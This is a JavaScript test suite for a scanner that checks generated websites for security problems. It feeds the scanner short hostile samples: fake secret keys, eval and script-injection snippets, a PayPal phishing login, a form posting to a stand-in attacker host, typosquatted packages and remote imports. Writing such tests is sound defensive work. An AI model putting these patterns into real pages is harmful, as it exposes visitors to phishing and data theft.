// Tests for the automatic security scan of generated websites. Run: npm test
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { autoFixSecurity, scanFiles } from '../src/security/scanner.js';
import { mockFiles } from '../src/ai/mock.js';

const rules = (result) => result.findings.map((f) => f.rule);

test('a normal generated site is secure', () => {
  const result = scanFiles(mockFiles('A bakery website in Chennai'));
  assert.equal(result.status, 'secure', JSON.stringify(result.findings));
});

test('leaked secrets block publishing', () => {
  // Fake keys are assembled at runtime so no key-shaped string sits in the repo.
  const fakeOpenRouter = ['sk', 'or', 'v1', '0123456789abcdef'.repeat(2)].join('-');
  const fakeAws = 'AKIA' + 'ABCDEFGHIJKLMNOP';
  const result = scanFiles({ '/App.js': `const key = '${fakeOpenRouter}';\nconst aws = '${fakeAws}';` });
  assert.equal(result.status, 'blocked');
  assert.equal(rules(result).filter((r) => r === 'secret').length, 2, 'one per key (they are on different lines)');
  assert.equal(result.findings[0].line, 1);
});

test('code injection patterns are blocked', () => {
  const result = scanFiles({
    '/App.js': [
      'eval(userInput);',
      "const f = new Function('return 1');",
      "setTimeout('alert(1)', 10);",
      "const s = document.createElement('script');",
      "<a href='javascript:alert(1)'>x</a>",
    ].join('\n'),
  });
  assert.equal(result.status, 'blocked');
  for (const r of ['eval', 'new-function', 'string-timer', 'script-injection', 'javascript-url']) assert.ok(rules(result).includes(r), r);
});

test('phishing-style pages are blocked, plain password fields only warned', () => {
  const phishing = scanFiles({ '/components/Login.js': "<h1>Verify your PayPal account</h1><input type='password' />" });
  assert.equal(phishing.status, 'blocked');
  assert.ok(rules(phishing).includes('phishing'));
  const plain = scanFiles({ '/components/Login.js': "<input type='password' placeholder='Password' />" });
  assert.equal(plain.status, 'warnings');
  assert.ok(rules(plain).includes('sensitive-input'));
});

test('forms posting to other sites and look-alike packages are blocked', () => {
  const result = scanFiles({
    '/App.js': "import { motion } from 'framer-motoin';\nimport x from 'left-pad-xyz';\n<form action='https://evil.example/collect'></form>",
  });
  assert.equal(result.status, 'blocked');
  assert.ok(rules(result).includes('external-form'));
  assert.ok(rules(result).includes('typosquat'));
  assert.ok(rules(result).includes('unknown-package'));
});

test('XSS sinks and outside requests are warnings', () => {
  const result = scanFiles({
    '/App.js': "<div dangerouslySetInnerHTML={{ __html: html }} />\nfetch('https://api.example.com/data');\nfetch('https://esm.sh/x');",
  });
  assert.equal(result.status, 'warnings');
  assert.deepEqual(rules(result).sort(), ['external-request', 'inner-html']);
});

test('autoFixSecurity adds rel=noopener and upgrades http links', () => {
  const fixed = autoFixSecurity("<a href='https://x.com' target='_blank'>X</a>\n<img src='http://example.com/a.png' />\n<a target=\"_blank\" rel=\"me\">y</a>");
  assert.match(fixed, /target='_blank' rel='noopener noreferrer'/);
  assert.match(fixed, /src='https:\/\/example\.com/);
  assert.match(fixed, /rel="me noopener noreferrer"/, "existing rel is kept and extended");
  assert.equal(scanFiles({ '/A.js': fixed }).counts.low, 0);
});

test('URL imports and computed import() are blocked', () => {
  const result = scanFiles({
    '/App.js': [
      "import a from '//esm.sh/gh/someone/repo/x.js';",
      "import('https://esm.sh/some-package');",
      'const name = getName(); import(name);',
      "import React from 'react';",
      "const Lazy = React.lazy(() => import('./components/Hero'));",
    ].join('\n'),
  });
  assert.equal(result.status, 'blocked');
  const found = result.findings.map((f) => `${f.rule}:${f.line}`);
  assert.ok(found.includes('url-import:1'), found.join());
  assert.ok(found.includes('url-import:2'), found.join());
  assert.ok(found.includes('dynamic-import:3'), found.join());
  assert.ok(!found.some((f) => f.endsWith(':4') || f.endsWith(':5')), 'normal and local lazy imports are fine');
});
